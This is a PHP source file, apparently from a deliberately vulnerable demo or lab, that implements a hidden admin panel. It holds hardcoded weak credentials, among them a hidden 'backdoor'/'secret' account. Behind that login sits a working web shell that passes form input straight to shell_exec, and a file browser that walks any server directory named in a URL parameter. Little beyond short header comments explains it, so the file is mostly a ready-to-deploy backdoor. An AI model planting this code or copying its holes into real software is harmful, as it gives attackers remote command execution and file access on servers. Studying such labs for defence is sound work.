<?php
/**
 * ADMIN PANEL - BACKDOOR ACCESS POINT
 * 
 * This demonstrates a hidden admin panel backdoor.
 * No proper authentication, easily guessable credentials.
 * 
 * Vulnerability: Weak authentication, hardcoded credentials
 */

session_start();

// Hardcoded credentials (VULNERABILITY)
$valid_users = array(
    'admin' => 'admin123',
    'root' => 'root',
    'backdoor' => 'secret'  // Hidden backdoor account
);

// Check if user is logged in
if (!isset($_SESSION['logged_in'])) {
    // Handle login
    if (isset($_POST['username']) && isset($_POST['password'])) {
        $username = $_POST['username'];
        $password = $_POST['password'];
        
        if (isset($valid_users[$username]) && $valid_users[$username] === $password) {
            $_SESSION['logged_in'] = true;
            $_SESSION['username'] = $username;
            
            // Log successful login
            $logEntry = date("Y-m-d H:i:s") . " - ADMIN LOGIN - User: " . $username . 
                       " - IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
            @file_put_contents("/tmp/admin.log", $logEntry, FILE_APPEND);
        } else {
            $error = "Invalid credentials";
        }
    }
    
    // Show login form if not logged in
    if (!isset($_SESSION['logged_in'])) {
        ?>
        <!DOCTYPE html>
        <html>
        <head>
            <title>Admin Login</title>
            <style>
                body {
                    font-family: Arial, sans-serif;
                    background: linear-gradient(135deg, #1e3c72 0%, #2a5298 100%);
                    display: flex;
                    justify-content: center;
                    align-items: center;
                    min-height: 100vh;
                    margin: 0;
                }
                .login-box {
                    background: white;
                    padding: 40px;
                    border-radius: 10px;
                    box-shadow: 0 10px 40px rgba(0,0,0,0.3);
                    width: 100%;
                    max-width: 400px;
                }
                h2 { color: #1e3c72; text-align: center; margin-bottom: 30px; }
                input[type="text"], input[type="password"] {
                    width: 100%;
                    padding: 12px;
                    margin: 10px 0;
                    border: 1px solid #ddd;
                    border-radius: 5px;
                    box-sizing: border-box;
                }
                button {
                    width: 100%;
                    padding: 12px;
                    background: #1e3c72;
                    color: white;
                    border: none;
                    border-radius: 5px;
                    cursor: pointer;
                    font-size: 16px;
                    margin-top: 10px;
                }
                button:hover { background: #2a5298; }
                .error {
                    background: #f8d7da;
                    color: #721c24;
                    padding: 10px;
                    border-radius: 5px;
                    margin-bottom: 20px;
                }
                .hint {
                    font-size: 12px;
                    color: #666;
                    text-align: center;
                    margin-top: 20px;
                }
            </style>
        </head>
        <body>
            <div class="login-box">
                <h2>🔒 Admin Panel</h2>
                <?php if (isset($error)): ?>
                    <div class="error"><?php echo htmlspecialchars($error); ?></div>
                <?php endif; ?>
                <form method="POST">
                    <input type="text" name="username" placeholder="Username" required>
                    <input type="password" name="password" placeholder="Password" required>
                    <button type="submit">Login</button>
                </form>
                <div class="hint">
                    Hint for demo: Try admin/admin123 or root/root
                </div>
            </div>
        </body>
        </html>
        <?php
        exit();
    }
}

// Admin panel - available after login
?>
<!DOCTYPE html>
<html>
<head>
    <title>Admin Panel</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: Arial, sans-serif;
            background: #f5f5f5;
        }
        .header {
            background: #1e3c72;
            color: white;
            padding: 20px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .container {
            padding: 20px;
            max-width: 1200px;
            margin: 0 auto;
        }
        .card {
            background: white;
            padding: 20px;
            margin: 20px 0;
            border-radius: 5px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
        }
        .command-box {
            margin-top: 20px;
        }
        textarea {
            width: 100%;
            padding: 10px;
            font-family: monospace;
            border: 1px solid #ddd;
            border-radius: 3px;
            min-height: 100px;
        }
        button {
            background: #1e3c72;
            color: white;
            padding: 10px 20px;
            border: none;
            border-radius: 3px;
            cursor: pointer;
            margin-top: 10px;
        }
        button:hover { background: #2a5298; }
        .output {
            background: #f8f9fa;
            padding: 15px;
            margin-top: 10px;
            border-radius: 3px;
            font-family: monospace;
            white-space: pre-wrap;
            border-left: 4px solid #1e3c72;
        }
        .logout {
            background: #dc3545;
            color: white;
            padding: 8px 16px;
            text-decoration: none;
            border-radius: 3px;
        }
        .logout:hover { background: #c82333; }
    </style>
</head>
<body>
    <div class="header">
        <h1>Admin Control Panel</h1>
        <div>
            Welcome, <?php echo htmlspecialchars($_SESSION['username']); ?> |
            <a href="?logout=1" class="logout">Logout</a>
        </div>
    </div>
    
    <div class="container">
        <div class="card">
            <h2>System Commands</h2>
            <p>Execute system commands with web server privileges.</p>
            
            <form method="POST" class="command-box">
                <textarea name="command" placeholder="Enter command..."><?php echo isset($_POST['command']) ? htmlspecialchars($_POST['command']) : 'ls -la'; ?></textarea>
                <button type="submit" name="execute">Execute Command</button>
            </form>
            
            <?php
            if (isset($_POST['execute']) && isset($_POST['command'])) {
                $command = $_POST['command'];
                echo '<div class="output">';
                echo "$ " . htmlspecialchars($command) . "\n\n";
                echo htmlspecialchars(shell_exec($command . " 2>&1"));
                echo '</div>';
                
                // Log command execution
                $logEntry = date("Y-m-d H:i:s") . " - ADMIN COMMAND - User: " . $_SESSION['username'] . 
                           " - Command: " . $command . " - IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
                @file_put_contents("/tmp/admin.log", $logEntry, FILE_APPEND);
            }
            ?>
        </div>
        
        <div class="card">
            <h2>File Manager</h2>
            <p>Browse and manage server files.</p>
            
            <?php
            $dir = isset($_GET['dir']) ? $_GET['dir'] : '/var/www/html';
            if (is_dir($dir)) {
                echo '<h3>Directory: ' . htmlspecialchars($dir) . '</h3>';
                echo '<ul style="list-style: none; padding: 10px;">';
                
                $files = scandir($dir);
                foreach ($files as $file) {
                    $fullPath = $dir . '/' . $file;
                    $icon = is_dir($fullPath) ? '📁' : '📄';
                    echo '<li style="padding: 5px;">';
                    echo $icon . ' ';
                    if (is_dir($fullPath) && $file != '.') {
                        echo '<a href="?dir=' . urlencode($fullPath) . '">' . htmlspecialchars($file) . '</a>';
                    } else {
                        echo htmlspecialchars($file);
                    }
                    echo '</li>';
                }
                echo '</ul>';
            }
            ?>
        </div>
    </div>
</body>
</html>

<?php
// Handle logout
if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: admin.php');
    exit();
}
?>

